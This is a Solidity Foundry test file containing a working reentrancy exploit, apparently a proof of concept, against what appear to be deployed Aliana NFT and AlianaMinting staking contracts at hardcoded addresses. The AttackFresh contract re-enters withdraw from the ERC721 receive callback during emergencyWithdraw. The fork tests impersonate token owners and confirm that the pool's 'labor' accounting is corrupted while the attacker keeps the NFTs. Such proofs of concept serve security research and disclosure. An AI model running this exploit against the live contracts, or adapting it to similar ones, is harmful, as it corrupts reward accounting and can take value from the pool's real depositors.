pragma solidity ^0.8.20;
import "../src/Vm.sol";

interface IAliana {
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address, address, uint256) external;
    function setApprovalForAll(address, bool) external;
    function getAliana(uint256) external view returns (uint256,uint256,uint256,uint256,uint256);
}
interface IAlianaMinting {
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function emergencyWithdraw() external;
    function labor() external view returns (uint256);
    function rewardToDistribute() external view returns (uint256);
    function depositedBalanceOf(address) external view returns (uint256);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IRx { function onERC721Received(address,address,uint256,bytes calldata) external returns (bytes4); }

contract AttackFresh is IRx {
    IAliana constant GFA = IAliana(0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540);
    IAlianaMinting public constant MINT = IAlianaMinting(0xdAE9c3b046171c0f5f8B295655b1bcB92C245938);
    uint256[] public ids;
    bool public inCb;
    bool public modeNested;
    uint256 public callbacks;
    function openApproval() external { GFA.setApprovalForAll(address(MINT), true); }
    function seedStale(uint256[] calldata a) external {
        modeNested = false;
        for (uint256 i=0;i<a.length;i++) MINT.deposit(a[i]);
        MINT.emergencyWithdraw();
    }
    function run(uint256[] calldata a) external {
        ids = a;
        modeNested = true;
        for (uint256 i=0;i<a.length;i++) MINT.deposit(a[i]);
        MINT.emergencyWithdraw();
        modeNested = false;
    }
    function onERC721Received(address,address,uint256 tokenId,bytes calldata) external returns (bytes4) {
        callbacks++;
        if (modeNested && !inCb && msg.sender == address(GFA)) {
            inCb = true;
            for (uint256 i=0;i<ids.length;i++) {
                uint256 id = ids[i];
                if (id == tokenId) continue;
                if (GFA.ownerOf(id) == address(MINT)) MINT.withdraw(id);
            }
            inCb = false;
        }
        return 0x150b7a02;
    }
}

contract FreshReentrancy {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IAliana constant GFA = IAliana(0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540);
    IAlianaMinting constant MINT = IAlianaMinting(0xdAE9c3b046171c0f5f8B295655b1bcB92C245938);
    IERC20 constant GFT = IERC20(0x17Df9fBFC1CdAB0f90eDDC318C4f6FcADA730cf2);
    event log_named_uint(string key, uint256 val);
    function test_fresh_v1_two_token_reentrancy() public {
        require(MINT.labor() == 151579709, "fork state mismatch");
        uint256 T1 = 5024110; // lp 30452
        uint256 T2 = 4054238; // lp 27649
        uint256 labor0 = MINT.labor();
        ( , , , , uint256 lp1) = GFA.getAliana(T1);
        ( , , , , uint256 lp2) = GFA.getAliana(T2);
        emit log_named_uint("labor0", labor0);
        emit log_named_uint("lp1", lp1);
        emit log_named_uint("lp2", lp2);
        AttackFresh atk = AttackFresh(0x0000000000000000000000000000000000004444);
        vm.etch(address(atk), type(AttackFresh).runtimeCode);
        atk.openApproval();
        address o1 = GFA.ownerOf(T1);
        address o2 = GFA.ownerOf(T2);
        vm.prank(o1); GFA.transferFrom(o1, address(atk), T1);
        vm.prank(o2); GFA.transferFrom(o2, address(atk), T2);
        uint256[] memory ids = new uint256[](2); ids[0]=T1; ids[1]=T2;
        atk.run(ids);
        uint256 labor1 = MINT.labor();
        emit log_named_uint("labor1", labor1);
        emit log_named_uint("delta", labor0 - labor1);
        emit log_named_uint("callbacks", atk.callbacks());
        require(GFA.ownerOf(T1) == address(atk), "nft1");
        require(GFA.ownerOf(T2) == address(atk), "nft2");
        require(labor1 == labor0 - lp2, "delta mismatch");
        require(MINT.depositedBalanceOf(address(atk)) == 0, "position");
    }
    function test_fresh_v1_18_token_labor_corruption() public {
        uint256[] memory TOKS = new uint256[](18);
        TOKS[0]=6698720; TOKS[1]=6670727; TOKS[2]=3160096; TOKS[3]=6184920; TOKS[4]=6674991; TOKS[5]=6449217; TOKS[6]=6537939; TOKS[7]=6483043; TOKS[8]=1868443; TOKS[9]=5024110; TOKS[10]=6551764; TOKS[11]=5509072; TOKS[12]=5653759; TOKS[13]=1857915; TOKS[14]=4375095; TOKS[15]=1938249; TOKS[16]=6401416; TOKS[17]=5264763;
        uint256 L0 = MINT.labor();
        AttackFresh atk = AttackFresh(0x0000000000000000000000000000000000005555);
        vm.etch(address(atk), type(AttackFresh).runtimeCode);
        atk.openApproval();
        for (uint i=0;i<18;i++) {
            address o = GFA.ownerOf(TOKS[i]);
            vm.prank(o); GFA.transferFrom(o, address(atk), TOKS[i]);
        }
        uint256[] memory stale = new uint256[](9);
        uint256[] memory keys = new uint256[](9);
        for(uint i=0;i<9;i++){ stale[i]=TOKS[i]; keys[i]=TOKS[i+9]; }
        // seed 9 via deposit + emergencyWithdraw (returns them; leaves stale mapping)
        uint256[] memory seed = new uint256[](9);
        for(uint i=0;i<9;i++) seed[i]=stale[i];
        atk.seedStale(seed); // deposits 9, emergencyWithdraw returns all 9; mapping stays stale
        emit log_named_uint("after_seed_labor", MINT.labor());
        require(GFA.ownerOf(stale[0]) == address(atk), "seed not returned");
        // now 18-token stale-key round: deposit stale 9 (no keys) + keys 9, nested withdraw via callback
        // use fresh attack contract? Same contract retains stale mapping for stale 9, and keys 9 were not deposited yet.
        // deposit stale 9 + keys 9 with same AttackFresh requires a method; reuse run would deposit then emergencyWithdraw
        // and callback withdraws remaining tokens. run(TOKS) does exactly that.
        atk.run(TOKS);
        uint256 L1 = MINT.labor();
        emit log_named_uint("labor1", L1);
        emit log_named_uint("delta", L0 - L1);
        require(L1 < L0, "labor not reduced");
        for(uint i=0;i<18;i++) require(GFA.ownerOf(TOKS[i]) == address(atk), "nft not returned");
    }
}
